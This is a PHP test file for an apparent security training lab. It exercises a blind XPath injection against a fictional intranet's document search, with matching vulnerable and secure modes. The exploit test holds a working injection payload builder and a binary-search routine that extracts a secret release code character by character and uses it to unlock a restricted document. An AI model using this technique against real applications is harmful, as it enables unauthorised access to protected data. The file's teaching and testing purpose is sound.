<?php

declare(strict_types=1);

// BLIND-01 · Document search (documents.search) and the release form (documents.release).

use NexaCorp\Intranet\XPathQuote;

function blind_condition(string $condition): string
{
    return "policy') and " . $condition . " and ('a'='a";
}

const RELEASE_CODE_PATH = "/registry/document[@id='DOC-2026-0187']/release/@code";

test('BLIND-01 parity: legitimate searches are identical in both modes', function (): void {
    $vulnerable = seeded('vulnerable');
    $secure = seeded('secure');
    $searches = [['policy', 'internal'], ['', 'internal'], ['', 'public'], ['board', 'internal'], ['board', 'restricted'],
        ['minutes', 'confidential'], ["o'brien", 'internal'], ['Security', 'internal'], ['policy', 'nonsense']];
    foreach ($searches as [$q, $clearance]) {
        $v = op($vulnerable, 'documents.search', ['q' => $q, 'clearance' => $clearance]);
        $s = op($secure, 'documents.search', ['q' => $q, 'clearance' => $clearance]);
        same(comparable($v), comparable($s), "q='$q' as $clearance");
    }
    $policies = op($secure, 'documents.search', ['q' => 'policy', 'clearance' => 'internal']);
    check(count($policies['result']['documents']) > 3, 'policy search finds documents');
    $order = array_column($policies['result']['documents'], 'updated');
    $sorted = $order;
    rsort($sorted);
    same($sorted, $order, 'newest first');
    foreach ($policies['result']['documents'] as $document) {
        check(in_array($document['classification'], ['public', 'internal'], true), $document['id'] . ' within clearance');
        same(['id', 'title', 'type', 'version', 'owner', 'department', 'updated', 'classification'],
            array_keys($document), 'result fields');
    }
    same($policies['meta']['selected'], ids($policies), 'meta.selected = ids returned');
    same(50, count(ids(op($secure, 'documents.search', ['q' => '', 'clearance' => 'restricted']))), 'at most 50');
    check(!in_array('DOC-2026-0187', ids(op($secure, 'documents.search', ['q' => 'board', 'clearance' => 'internal'])), true),
        'restricted board pack hidden from internal clearance');
    check(in_array('DOC-2026-0187', ids(op($secure, 'documents.search', ['q' => 'board', 'clearance' => 'restricted'])), true),
        'board pack listed for restricted clearance');
});

test('BLIND-01 exploit: the boolean oracle and index-trick extraction work in vulnerable mode', function (): void {
    $server = seeded('vulnerable');
    $code = RELEASE_CODE_PATH;
    $true = op($server, 'documents.search', ['q' => blind_condition("substring($code,1,1)='K'"), 'clearance' => 'internal']);
    $false = op($server, 'documents.search', ['q' => blind_condition("substring($code,1,1)='A'"), 'clearance' => 'internal']);
    check(count(ids($true)) > 0, 'true condition lists the policy documents');
    same([], ids($false), 'false condition lists nothing');
    same(ids(op($server, 'documents.search', ['q' => 'policy', 'clearance' => 'internal'])), ids($true),
        'true condition lists exactly the policy documents');
    check(!in_array('DOC-2026-0187', ids($true), true), 'the restricted document itself is never listed');
    $index = static fn (int $n, int $k): string => blind_condition("string-length(substring-before('" . CODE_ALPHABET
        . "',substring($code,$n,1))) < $k");
    check(count(ids(op($server, 'documents.search', ['q' => $index(1, 16), 'clearance' => 'internal']))) > 0,
        'K is in the first half of the alphabet');
    same([], ids(op($server, 'documents.search', ['q' => $index(1, 9), 'clearance' => 'internal'])), 'index of K is not below 9');
    $extracted = '';
    $requests = 0;
    for ($n = 1; $n <= 8; $n++) {
        [$low, $high] = [0, 32];
        while ($high - $low > 1) {
            $mid = intdiv($low + $high, 2);
            $requests++;
            $listed = ids(op($server, 'documents.search', ['q' => $index($n, $mid), 'clearance' => 'internal']));
            [$low, $high] = $listed !== [] ? [$low, $mid] : [$mid, $high];
        }
        $extracted .= CODE_ALPHABET[$low];
    }
    same(RELEASE_CODE, $extracted, 'release code extracted');
    same(40, $requests, 'five requests per character');
    $released = op($server, 'documents.release', ['id' => 'DOC-2026-0187', 'code' => $extracted]);
    same(true, $released['ok'], 'extracted code releases the document');
});

test('BLIND-01 exploit fails in secure mode (constant oracle, literal search text)', function (): void {
    $server = seeded('secure');
    $code = RELEASE_CODE_PATH;
    foreach (['K', 'A'] as $guess) {
        $q = blind_condition("substring($code,1,1)='$guess'");
        $r = op($server, 'documents.search', ['q' => $q, 'clearance' => 'internal']);
        same([true, []], [$r['ok'], ids($r)], "secure oracle with $guess");
        same("/registry/document[contains(concat(title,' ',keywords)," . XPathQuote::literal($q) . ')]',
            $r['meta']['expression'], 'q is inserted as one literal');
    }
    same([], ids(op($server, 'documents.search', ['q' => "policy') and ('a'='a", 'clearance' => 'internal'])), 'no injection');
});

test('BLIND-01 release form: right and wrong codes, unseeded lab', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        $wrong = op($server, 'documents.release', ['id' => 'DOC-2026-0187', 'code' => 'AAAAAAAA']);
        same([false, 'invalid_code', "That release code isn't valid."],
            [$wrong['ok'], $wrong['error']['kind'], $wrong['error']['message']], "wrong code ($mode)");
        $right = op($server, 'documents.release', ['id' => 'DOC-2026-0187', 'code' => RELEASE_CODE]);
        same(true, $right['ok'], "right code ($mode)");
        same(['type' => 'document.released', 'object' => 'DOC-2026-0187'], $right['meta']['event'], 'event');
        same(['DOC-2026-0187'], $right['meta']['selected'], 'selected');
        same(['id', 'title', 'type', 'version', 'owner', 'department', 'updated', 'classification', 'summary', 'keywords'],
            array_keys($right['result']['document']), 'released document fields');
        same('Board pack: Project Halcyon, December session', $right['result']['document']['title'], 'title');
        same('not_found', op($server, 'documents.release', ['id' => 'DOC-2024-0001', 'code' => ''])['error']['kind'],
            'an unrestricted document has no release form');
        same('invalid_code', op($server, 'documents.release', ['id' => 'DOC-2026-0203', 'code' => RELEASE_CODE])['error']['kind'],
            'the code belongs to one document only');
    }
    $fresh = server();
    same('invalid_code', op($fresh, 'documents.release', ['id' => 'DOC-2026-0187', 'code' => ''])['error']['kind'],
        'unseeded lab: the empty code never releases');
});
